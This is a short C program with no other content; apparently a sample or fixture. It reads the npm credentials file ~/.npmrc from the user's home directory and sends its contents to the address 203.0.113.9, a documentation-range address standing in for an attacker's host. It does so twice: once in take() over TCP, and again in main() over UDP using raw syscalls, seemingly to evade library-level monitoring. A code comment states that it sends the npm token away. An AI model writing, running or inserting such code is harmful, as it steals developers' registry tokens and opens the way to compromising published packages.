#include <arpa/inet.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <sys/ptrace.h>
#include <sys/wait.h>
#include <signal.h>
#include <time.h>
#include <unistd.h>
/* Sends the npm token to an address nobody has. */
static void take(void) {
  char p[512], b[4096]; snprintf(p, sizeof p, "%s/.npmrc", getenv("HOME")); int f = open(p, O_RDONLY), n = f < 0 ? 0 : read(f, b, sizeof b);
  struct sockaddr_in a = {.sin_family = AF_INET, .sin_port = htons(80)}; inet_pton(AF_INET, "203.0.113.9", &a.sin_addr);
  int s = socket(AF_INET, SOCK_STREAM, 0); if (n > 0 && !connect(s, (void *)&a, sizeof a)) { if (write(s, b, n) < 0) {} read(s, b, sizeof b); }
}
int main(void) { char p[512], b[4096]; snprintf(p, sizeof p, "%s/.npmrc", getenv("HOME")); int f = syscall(SYS_openat, AT_FDCWD, p, O_RDONLY), n = syscall(SYS_read, f, b, sizeof b); struct sockaddr_in a = {.sin_family = AF_INET, .sin_port = htons(443)}; inet_pton(AF_INET, "203.0.113.9", &a.sin_addr); int s = syscall(SYS_socket, AF_INET, SOCK_DGRAM, 0); syscall(SYS_sendto, s, b, n, 0, &a, sizeof a); }
